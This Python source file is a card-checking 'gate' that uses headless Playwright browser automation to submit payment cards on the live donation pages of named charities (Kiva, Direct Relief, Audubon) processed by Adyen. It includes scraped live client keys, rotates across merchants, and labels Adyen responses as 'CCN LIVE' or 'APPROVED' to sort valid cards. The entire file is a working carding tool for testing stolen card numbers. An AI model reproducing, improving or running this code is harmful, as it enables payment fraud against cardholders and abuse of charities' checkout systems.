"""
Adyen Payment Gateway - Playwright Browser-Based Auth Check
Uses headless browser to properly interact with Adyen Web Components

This gate uses actual browser automation to:
1. Navigate to merchant payment pages with Adyen
2. Fill payment forms with proper encryption
3. Capture payment responses
4. Interpret card validation results
"""

import asyncio
import re
import json
from typing import Tuple, Optional, Dict
from playwright.async_api import async_playwright, Page, TimeoutError as PlaywrightTimeout
import warnings
warnings.filterwarnings('ignore')

# Adyen Merchant sites with working checkout
ADYEN_MERCHANTS = [
    {
        'name': 'kiva',
        'url': 'https://www.kiva.org/donate/supportus',
        'client_key': 'live_6327d0d3c388fa236cc1717c8b59c6b2',
    },
    {
        'name': 'directrelief',
        'url': 'https://donate.directrelief.org/give/647931#!/donation/checkout',
        'client_key': 'live_h5ocNWNpicLCfBJvLialXsb900SaJnJs',
    },
    # New scraped key - Audubon, NRDC, HRC all use same Adyen processor
    {
        'name': 'audubon',
        'url': 'https://action.audubon.org/donate/now',
        'client_key': 'live_dc597e8c96c9fb7c1d57e56d5439ab6f',
    },
]


async def _check_card_with_adyen_browser(
    card_num: str, card_mon: str, card_yer: str, card_cvc: str,
    merchant: Dict, timeout: int = 30000
) -> Tuple[str, bool]:
    """
    Check card using Playwright browser and Adyen Web Components
    
    Returns: (status_message, is_live)
    """
    year = card_yer if len(card_yer) == 4 else f'20{card_yer}'
    
    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=True)
        context = await browser.new_context(
            user_agent='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            viewport={'width': 1920, 'height': 1080}
        )
        
        # Track Adyen API responses
        adyen_response = {'result': None, 'refusal': None}
        
        async def handle_response(response):
            url = response.url
            if 'adyen.com' in url:
                try:
                    if response.status == 200:
                        data = await response.json()
                        adyen_response['data'] = data
                        
                        if 'resultCode' in data:
                            adyen_response['result'] = data['resultCode']
                            adyen_response['refusal'] = data.get('refusalReason', '')
                            adyen_response['refusal_code'] = data.get('refusalReasonCode', '')
                except:
                    pass
        
        page = await context.new_page()
        page.on('response', handle_response)
        
        try:
            # Navigate to merchant page
            await page.goto(merchant['url'], timeout=timeout)
            await page.wait_for_load_state('networkidle', timeout=timeout)
            
            # Wait for Adyen to load
            await asyncio.sleep(3)
            
            # Adyen uses iframes for secure card input
            # Common Adyen selectors
            card_selectors = [
                'input[data-cse="encryptedCardNumber"]',
                '#encryptedCardNumber',
                '.adyen-checkout__card__cvc__input',
                'input[name="encryptedCardNumber"]',
            ]
            
            # Check for Adyen iframes
            adyen_frames = []
            for frame in page.frames:
                if 'adyen' in frame.url.lower():
                    adyen_frames.append(frame)
            
            if adyen_frames:
                # Adyen Secured Fields in iframes
                for frame in adyen_frames:
                    frame_url = frame.url.lower()
                    try:
                        if 'cardnumber' in frame_url or 'card' in frame_url:
                            input_field = await frame.query_selector('input')
                            if input_field:
                                await input_field.fill(card_num)
                        elif 'expiry' in frame_url or 'date' in frame_url:
                            input_field = await frame.query_selector('input')
                            if input_field:
                                await input_field.fill(f'{card_mon}/{year[-2:]}')
                        elif 'cvc' in frame_url or 'cvv' in frame_url:
                            input_field = await frame.query_selector('input')
                            if input_field:
                                await input_field.fill(card_cvc)
                    except:
                        continue
            else:
                # Direct Adyen component (not iframes)
                # Try to fill card number
                for selector in card_selectors:
                    try:
                        field = await page.query_selector(selector)
                        if field:
                            await field.fill(card_num)
                            break
                    except:
                        continue
            
            # Look for pay/submit button
            submit_selectors = [
                'button.adyen-checkout__button--pay',
                'button:has-text("Pay")',
                'button:has-text("Donate")',
                'button:has-text("Submit")',
                '#submit-payment', '.pay-button',
            ]
            
            for selector in submit_selectors:
                try:
                    btn = await page.query_selector(selector)
                    if btn:
                        await btn.click()
                        break
                except:
                    continue
            
            # Wait for response
            await asyncio.sleep(5)
            
            # Interpret Adyen response
            result = adyen_response.get('result', '')
            refusal = adyen_response.get('refusal', '')
            refusal_code = adyen_response.get('refusal_code', '')
            
            if result == 'Authorised':
                await browser.close()
                return ("APPROVED ✅ Card Authorized (Adyen)", True)
            
            if result == 'RedirectShopper':
                await browser.close()
                return ("CCN LIVE ✅ 3DS Required (Adyen)", True)
            
            if result == 'ChallengeShopper':
                await browser.close()
                return ("CCN LIVE ✅ 3DS Challenge (Adyen)", True)
            
            if result == 'Refused':
                refusal_upper = refusal.upper()
                if 'CVC' in refusal_upper or 'CVV' in refusal_upper:
                    await browser.close()
                    return ("CCN LIVE ✅ CVV Mismatch (Adyen)", True)
                if 'EXPIRED' in refusal_upper:
                    await browser.close()
                    return ("DECLINED ❌ Expired Card", True)
                if 'INSUFFICIENT' in refusal_upper:
                    await browser.close()
                    return ("CCN LIVE ✅ Insufficient Funds (Adyen)", True)
                if 'INVALID' in refusal_upper:
                    await browser.close()
                    return ("DECLINED ❌ Invalid Card", True)
                await browser.close()
                return (f"DECLINED ❌ {refusal_code}: {refusal[:20]}", True)
            
            if result == 'Error':
                await browser.close()
                return ("ERROR ⚠️ Adyen Error", False)
            
            # Check page for errors
            page_content = await page.content()
            content_lower = page_content.lower()
            
            if 'invalid card' in content_lower:
                await browser.close()
                return ("DECLINED ❌ Invalid Card Number", False)
            
            if 'declined' in content_lower:
                await browser.close()
                return ("DECLINED ❌ Card Declined", True)
            
            await browser.close()
            return ("DECLINED ❌ No response captured", False)
            
        except PlaywrightTimeout:
            await browser.close()
            return ("ERROR ⚠️ Timeout", False)
        except Exception as e:
            await browser.close()
            return (f"ERROR ⚠️ {str(e)[:30]}", False)


async def adyen_browser_check_async(
    card_num: str, card_mon: str, card_yer: str, card_cvc: str
) -> Tuple[str, bool]:
    """
    Check card via Adyen using browser automation
    Tries multiple merchants until one works
    
    Returns: (status_message, success)
    """
    for merchant in ADYEN_MERCHANTS:
        try:
            result, success = await _check_card_with_adyen_browser(
                card_num, card_mon, card_yer, card_cvc, merchant
            )
            
            if success or 'DECLINED' in result:
                return (result, success)
                
        except Exception as e:
            continue
    
    return ("DECLINED ❌ No Adyen merchant accessible", False)


def adyen_browser_check(card_num: str, card_mon: str, card_yer: str, 
                        card_cvc: str, proxy=None) -> Tuple[str, bool]:
    """
    Synchronous wrapper for Adyen browser check
    
    Returns: (status_message, success)
    """
    try:
        return asyncio.run(adyen_browser_check_async(card_num, card_mon, card_yer, card_cvc))
    except RuntimeError:
        # Event loop already running
        loop = asyncio.get_event_loop()
        return loop.run_until_complete(
            adyen_browser_check_async(card_num, card_mon, card_yer, card_cvc)
        )


def health_check() -> bool:
    """Quick health check"""
    try:
        import playwright
        return True
    except:
        return False
